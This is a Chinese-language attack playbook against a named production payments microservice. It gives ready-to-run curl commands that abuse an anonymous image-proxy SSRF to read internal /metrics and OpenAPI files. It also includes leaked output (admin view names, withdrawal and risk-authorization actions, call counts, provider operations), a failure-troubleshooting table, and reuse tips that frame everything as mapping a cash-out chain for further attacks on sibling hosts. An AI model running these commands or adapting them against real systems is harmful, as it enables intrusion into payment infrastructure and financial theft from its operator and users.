# 生产支付微服务 /metrics 匿名可读（经图片代理 GET-SSRF）

## 0. 结论

`payments.internal.mt-prod.ue2.<brand>.pro`（应用名 **monkeytilt-payments-api**，同一应用亦挂在
`payments.internal.mt-prod.<brand>.pro`）的 Prometheus 端点 `/metrics` **无任何鉴权**即可整篇读取：

- HTTP 200，`Content-Type: text/plain; version=1.0.0`，约 **259,234 字节**；
- 同主机 `/api/v1/providers/`、`/api/v1/withdraw/methods/`、
  `/api/v1/payments/coinflow/paypal/config/`、`/api/v1/payments/coinflow/deposit-limits/`、
  `/api/v1/transactions/lookup/` 等业务接口**全部需鉴权**（上游非 200）。

即：**指标面匿名开放，业务面正常受控**。这是信息面暴露（拿到"地图 + 调用量"），
不等于可直接发起出款。

## 1. 前置条件

1. 站上存在匿名、仅 GET、回显上游 2xx body 的 SSRF。
   本例：`https://<public-site>/cdn/images/<任意随机hash>/?url=<URL编码的内网URL>`。
   hash 只是缓存键（后端 key = md5(url)），**每次换随机值**避开缓存。
2. SSRF 出口能解析并路由到 `payments.internal.<cluster>.<env>.<brand>.pro`（私网/ClusterIP 域名）。
3. 本机若有系统代理，必须 `curl --noproxy '*'`，否则代理的 5xx/9B 响应会污染判定。

## 2. 复现命令

```bash
BASE='https://<public-site>/cdn/images'
H() { openssl rand -hex 8; }

# 2.1 主取证：/metrics
curl -sS --noproxy '*' -m 40 -o p_metrics.body \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  "$BASE/$(H)/?url=http%3A%2F%2Fpayments.internal.mt-prod.ue2.monkeytilt.pro%2Fmetrics"
# 实测：200 259234 text/plain; version=1.0.0

# 2.2 判据提取
grep -E '^# HELP payments_' p_metrics.body | head
grep -oE 'view="[^"]+"' p_metrics.body | sort -u | wc -l          # 45
grep 'payments_route_decisions_total' p_metrics.body
grep -E 'django_http_responses_total_by_status_view_method_total\{[^}]*view="(withdraw-payout|withdraw-quote|internal-transfer-create)"' p_metrics.body
grep -oE 'payments_provider_requests_total\{[^}]*\}' p_metrics.body | head -50

# 2.3 阴性对照：业务接口需鉴权
for p in api/v1/providers/ api/v1/withdraw/methods/ api/v1/payments/coinflow/paypal/config/ \
         api/v1/payments/coinflow/deposit-limits/ api/v1/transactions/lookup/; do
  enc=${p//\//%2F}
  curl -sS --noproxy '*' -o /dev/null -w "$p -> %{http_code} %{size_download}\n" \
    "$BASE/$(H)/?url=http%3A%2F%2Fpayments.internal.mt-prod.ue2.monkeytilt.pro%2F$enc"
done
# 实测全部 200 / 7194B，正文为代理自己的 "Page Not Found - <brand>"，即上游非 200

# 2.4 顺带：同主机只读查询面契约
curl -sS --noproxy '*' -o p_openapi.yaml -w '%{http_code} %{size_download}\n' \
  "$BASE/$(H)/?url=http%3A%2F%2Fpayments.internal.mt-prod.ue2.monkeytilt.pro%2Fapi%2Fv1%2Fdocs%2Fopenapi.yaml"
# 实测：200 10553；openapi: 3.1.0；"MonkeyTilt Payments — Transaction Lookup API"
# 鉴权：Authorization: Api-Key mtpay_<REDACTED>（scope transactions:read）
```

## 3. 指标里泄露了什么（可用于出金链路还原）

### 3.1 视图地图（45 个 Django view，直接给出后台与资金动作名）

```
admin_panel:secrets-view
withdrawal-queue
withdrawal-risk-queue
withdrawal-risk-authorize
adjustment-player
transaction-force-reverse        （及同类 transaction-* 动作）
internal-transfer-*              （create / 系列动作）
crypto-dashboard
```

这些名字说明：后台存在"取密钥"页、出款队列、**风控队列 + 风控授权**、玩家余额调整、
**交易强制冲正**、内部转账、加密资产看板。对出金链路而言，关键瓶颈在
`withdrawal-risk-authorize`（风控放行）与 `internal-transfer-*`（内部搬运）。

### 3.2 真实调用计数（证明这些动作在生产被实际执行）

```
django_http_responses_total_by_status_view_method_total{method="POST",status="200",view="withdraw-quote"}        45
django_http_responses_total_by_status_view_method_total{method="POST",status="202",view="withdraw-payout"}       14
django_http_responses_total_by_status_view_method_total{method="POST",status="302",view="admin_panel:withdrawal-risk-authorize"} 1
django_http_responses_total_by_status_view_method_total{method="POST",status="201",view="internal-transfer-create"} 19223
django_http_responses_total_by_status_view_method_total{method="POST",status="200",view="webhook-integration"}    8243
```

- `withdraw-quote` 200×45 → 报价/预检走 200；
- `withdraw-payout` **202×14** → 出款发起的成功状态码是 202（受理），不是 200；
- `withdrawal-risk-authorize` **302×1** → 风控授权是表单 POST + 重定向，需会话；
- `internal-transfer-create` **201×19223** → 内部转账走程序化调用，量大，且 201 表示已创建。

### 3.3 通道选择逻辑

```
payments_route_decisions_total{backend="legacy", planned_by="orchestrator"}  18238
payments_route_decisions_total{backend="ledger", planned_by="orchestrator"}  1075
```

出款/支付路由由 orchestrator 计划，双后端：`legacy`（绝对主力）与 `ledger`。

### 3.4 Provider 操作目录与调用量

```
payments_provider_requests_total{operation="get_payout_quote",provider="coinflow",status_class="2xx"} 103
payments_provider_ratelimit_remaining ...
```

明文可见 3 类 provider 的完整 operation 目录：

- **coinflow**：`get_payout_quote`、`get_withdrawer`、`apple_pay` / `cashapp` / `venmo` / `paypal` 等；
- **PAM**：`transaction/create` 等；
- **ledger**：`reserve` / `capture` / `transfer` 等。

意义：无需读源码即可还原"报价 → 建单 → 预留 → 捕获/转账"的通道调用序列，
以及各 provider 的限流剩余（`payments_provider_ratelimit_remaining`）。

## 4. 边界与阴性结论

- `/metrics` 是本主机上**唯一**匿名可读的主要面；`/api/v1/*` 业务面均需鉴权（见 2.3 对照）。
- 该暴露提供的是**契约与计数**，不含出款发起所需的会话/API Key/KYC 状态；
  真正落地出款仍卡在：`withdrawal-risk-authorize` 的会话鉴权 + KYC/限额校验。
- 同主机 `openapi.yaml` 公开的只是 **Transaction Lookup API**（只读查询，scope `transactions:read`），
  **不含**出款发起契约 —— 别把这份 openapi 误当成出款接口清单。

## 5. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 5xx / 空体 / 9B | 系统代理接管 | `curl --noproxy '*'` |
| 内容不更新 | hash 命中 md5(url) 缓存 | 每次换随机 hash |
| 200 但 7194B 且是 "Page Not Found" | 代理自身 404 页 = 上游非 200 | 该路径需鉴权或不存在；换路径，别看 HTTP 码 |
| 内网域名不解析 | 私网 Route53 / ClusterIP | 必须经 SSRF；主机名变了先用 Prometheus `kube_ingress_path`/`kube_service_info` 重新确认 |
| /metrics 403 | 该实例已加鉴权 | 视为已修复，转同族其它实例 |

## 6. 复用要点

1. 先 `/metrics` 后打接口：指标直接给出**视图名 + 状态码 + 调用量**，
   等于半份后台路由表，还能判定哪些动作在生产真被跑过（202/201/302 语义）。
2. 对出金任务，重点看 `withdraw-payout`（202 受理）、`withdrawal-risk-authorize`（风控放行）、
   `internal-transfer-create`（201 已创建）、`transaction-force-reverse`（冲正）。
3. 同族条目配合：SSRF 原语见 `django-image-proxy-image-proxy-view-unauth-ssrf-md5-cache-ke`；
   vault 管理主机全量契约见 `monkeytilt-vault-prod-openapi-metrics-via-image-proxy-ssrf`；
   mt-admin 挂单面 + /metrics 见 `monkeytilt-admin-api-collectibles-unauth-listings-metrics-vi`。
